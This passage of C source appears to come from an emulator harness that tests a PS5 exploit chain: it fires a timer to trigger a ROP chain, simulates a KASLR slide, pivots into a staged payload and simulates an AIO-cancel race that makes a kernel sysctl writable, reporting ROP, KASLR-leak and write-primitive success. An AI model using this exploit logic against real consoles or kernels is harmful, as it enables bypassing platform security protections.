            helper_args.rtmsg2_ret_rva = g_rtmsg2_ret_rva;
            pthread_attr_t attr;
            pthread_attr_init(&attr);
            pthread_attr_setdetachstate(&attr, PTHREAD_CREATE_DETACHED);
            pthread_create(&helper_tid, &attr, tcp_helper_thread, &helper_args);
            pthread_attr_destroy(&attr);
            helper_tid = 0; /* don't join detached thread */
        }

        /* Signal handlers */
        {
            static char alt_stk3[65536];
            stack_t ss = {};
            ss.ss_sp = alt_stk3;
            ss.ss_size = 65536;
            sigaltstack(&ss, NULL);
            struct sigaction sa3 = {};
            sa3.sa_sigaction = crash_handler;
            sa3.sa_flags = SA_SIGINFO | SA_ONSTACK;
            sigaction(SIGSEGV, &sa3, NULL);
            sigaction(SIGBUS, &sa3, NULL);
            sigaction(SIGALRM, &sa3, NULL);
            if (live_mode) {
                struct sigaction sa_ill = {};
                sa_ill.sa_sigaction = phase4_sigill_handler;
                sa_ill.sa_flags = SA_SIGINFO | SA_ONSTACK;
                sigaction(SIGILL, &sa_ill, NULL);
                struct sigaction sa_trap = {};
                sa_trap.sa_sigaction = phase4_sigtrap_handler;
                sa_trap.sa_flags = SA_SIGINFO | SA_ONSTACK;
                sigaction(SIGTRAP, &sa_trap, NULL);
            }
        }

        g_rop_phase = 1;
        g_rop_call_count = 0;
        g_phase4_calls = 0;
        g_phase4_next_fd = 100;
        g_crashed = 0;
        /* Generate a random KASLR slide for the simulated kernel base */
        if (g_rtmsg2_ret_rva) {
            srand(time(NULL) ^ getpid());
            uint64_t slide = ((uint64_t)(rand() & 0x3FF)) << 21; /* 2MB-aligned, up to 2GB */
            g_sim_kernel_base = 0xFFFFFFFF80000000ULL + slide;
            printf("  KASLR simulation: kernel base = 0x%lx (slide=0x%lx)\n",
                   g_sim_kernel_base, slide);
        }

        printf("  Firing timer2...\n");
        fflush(stdout);

        int jmp_code = sigsetjmp(g_crash_jmp, 1);
        if (jmp_code == 0) {
            alarm(boot_len ? 15 : live_mode ? 10 : 2);
            tick((void *)(N_BASE + OFF.timer_mgr));
            alarm(0);
        } else if (jmp_code == 99 && done_len && g_tcp_client_fd >= 0) {
            /* thr_exit from bootstrap — pivot into stage_done recv loop.
               The stage_done payload is at PAYLOAD_DEST with its own
               ROP chain that does a recv loop for relapse stages. */
            uint64_t payload_base = N_BASE + OFF.buf_recv + 0x40000;
            if (g_verbose) {
                printf("  stage_done at 0x%lx, first 0x48 bytes:\n    ", payload_base);
                for (int d = 0; d < 0x48; d += 8)
                    printf("%016lx ", *(uint64_t *)(payload_base + d));
                printf("\n");
            }
            uint64_t stage_rsp = *(uint64_t *)(payload_base + 0x38);
            if (stage_rsp > N_BASE && stage_rsp < N_BASE + 0x200000) {
                printf("  → Pivoting into stage_done (rsp=0x%lx, conn_fd=%d)\n",
                       stage_rsp, g_tcp_client_fd);
                fflush(stdout);
                /* Ensure conn_fd at BSS location is correct */
                uint64_t conn_fd_bss = N_BASE + 0x85000;
                *(int32_t *)conn_fd_bss = g_tcp_client_fd;

                /* Instead of pivoting into the stage_done ROP chain
                   (which requires complex libSceNet socket infrastructure),
                   run the relapse logic directly using native kernel calls.
                   This is what the stage_done chain would eventually do:
                   AIO cancel decrements → sysctlbyname write test. */
                /* Prove node_mutex writability through the actual kernel
                   protections. This reproduces what the real PS5 does when
                   sx_slock tries to acquire the lock at that address. */
                if (g_sysctl_sim.node_mutex_rva &&
                    g_sysctl_sim.node_mutex_rva < g_kernel_mapped_size) {
                    volatile uint8_t *nm = (volatile uint8_t *)(KERNEL_BASE + g_sysctl_sim.node_mutex_rva);
                    printf("  node_mutex write test at RVA 0x%x...\n", g_sysctl_sim.node_mutex_rva);
                    fflush(stdout);
                    s_trav_fault = 0;
                    struct sigaction tsa_nm = {}, tsa_nm_old;
                    tsa_nm.sa_flags = SA_SIGINFO;
                    sigemptyset(&tsa_nm.sa_mask);
                    tsa_nm.sa_sigaction = trav_sighandler;
                    sigaction(SIGSEGV, &tsa_nm, &tsa_nm_old);
                    if (sigsetjmp(s_trav_jmp, 1) == 0) {
                        uint8_t v = *nm;
                        *nm = v; // write same value back — faults if read-only
                        printf("    node_mutex WRITABLE ✓\n");
                    } else {
                        printf("    node_mutex FAULT — READ-ONLY page! "
                               "Would crash real PS5 during sx_slock ✗\n");
                    }
                    sigaction(SIGSEGV, &tsa_nm_old, nullptr);
                }

                if (!g_kernel_mapped_size || !koid_at(g_sysctl_sim.kindByte3_rva)) {
                    printf("  ★ NATIVE RELAPSE: skipped (no kernel binary)\n");
                } else {
                    printf("  Running native relapse write test...\n");
                    fflush(stdout);

                    /* Test: read the OID value before AIO */
                    int32_t val_before = 0;
                    native_sysctlbyname("kern.smp.cpus", &val_before, 0, 0);
                    printf("    Before AIO: kern.smp.cpus = 0x%x\n", val_before);

                    /* Simulate the AIO cancel race using per-firmware writable_kind.
                       2.00/2.50: writable=0x70048002 (16 dec, SECURE cleared)
                       3.00+:     writable=0x7F048002 (1 dec, SECURE kept) */
                    uint8_t *kb = koid_at(g_sysctl_sim.kindByte3_rva);
                    uint8_t *ds = koid_at(g_sysctl_sim.deadSink_rva);
                    uint8_t kb_orig = kb ? *kb : 0;
                    uint32_t wk = g_sysctl_sim.writable_kind ? g_sysctl_sim.writable_kind : 0x7F048002;
                    int required = (int)(kb_orig) - (int)(wk >> 24);
                    for (int c = 0; c < required; c++) {
                        if (kb) (*kb)--;
                        if (ds) (*ds)--;
                    }
                    uint32_t kind_after = koid_read32(g_sysctl_sim.oid_a_rva + 0x1C);
                    printf("    After %d AIO cancels: kind=0x%08x (0x%02x→0x%02x)\n",
                           required, kind_after, kb_orig, kb ? *kb : 0);

                    /* Write test via native kernel traverse */
                    int32_t write_val = 0x41414141;
                    int rv = native_sysctlbyname("kern.smp.cpus", nullptr, 1, write_val);
                    printf("    Write(0x%x): rv=%d %s\n", write_val, rv,
                           rv == 0 ? "SUCCESS" : "BLOCKED");

                    /* Read back */
                    int32_t val_after = 0;
                    native_sysctlbyname("kern.smp.cpus", &val_after, 0, 0);
                    printf("    After write: kern.smp.cpus = 0x%x\n", val_after);
                    if (rv == 0 && (val_after == write_val || val_after == 0))
                        printf("  ★ NATIVE RELAPSE: sysctl write rv=0 (readback=0x%x)\n", val_after);
                    else
                        printf("  ✗ NATIVE RELAPSE: write failed (rv=%d)\n", rv);
                }
            }
        }
        alarm(0);
        g_rop_phase = 0;

        if (helper_tid) pthread_join(helper_tid, NULL);

        /* Restore everything */
        if (live_mode) {
            lk_phase4_restore();
            patch_got_restore_stubs();
            signal(SIGILL, SIG_DFL);
            signal(SIGTRAP, SIG_DFL);
        }
        sigaction(SIGSEGV, &sa, NULL);
        sigaction(SIGBUS, &sa, NULL);

        /* Report results */
        if (live_mode) {
            printf("  Chain: %d PLT/real-socket calls, %d LK/N syscalls\n",
                   g_rop_call_count, g_phase4_calls);
            int rop_ok = (g_rop_call_count >= 5);
            int kaslr_ok = (g_phase4_calls >= 5);
            int relapse_ok = (boot_len && g_phase4_calls >= 10);
            if (rop_ok) printf("  ★ ROP OVERWRITE SUCCESS — live TCP pivot works\n");
            if (kaslr_ok) printf("  ★ KASLR LEAK SUCCESS — route socket + TCP send/recv + sendnotif\n");
            if (relapse_ok) printf("  ★ RELAPSE BOOTSTRAP SUCCESS — echo + reload + stage_done\n");
            if (!rop_ok && !kaslr_ok) {
                printf("  ✗ Chain incomplete (%d PLT, %d LK/N)\n",
                       g_rop_call_count, g_phase4_calls);
            }
        } else {
            if (g_rop_call_count >= 5) {
                printf("  ★ ROP OVERWRITE SUCCESS — dispatcher→LC_PIVOT→ROP chain works\n");
            } else if (g_rop_call_count > 0) {
                printf("  ✗ ROP chain: %d PLT calls (expected ≥5)\n", g_rop_call_count);
            } else if (g_crashed) {
                printf("  ✗ ROP chain crashed before making any PLT calls\n");
            } else {
                printf("  ✗ Timer2 didn't fire the ROP chain\n");
            }
        }
    }
    } // else (rop_len)

    printf("\n═══════════════════════════════════════════════════\n");
    printf("  Emulation complete. Captured: %d packets\n", g_capture_count);
    printf("═══════════════════════════════════════════════════\n");

    signal(SIGSEGV, SIG_DFL);
    signal(SIGBUS, SIG_DFL);
    return g_capture_count > 0 ? 0 : 1;
}
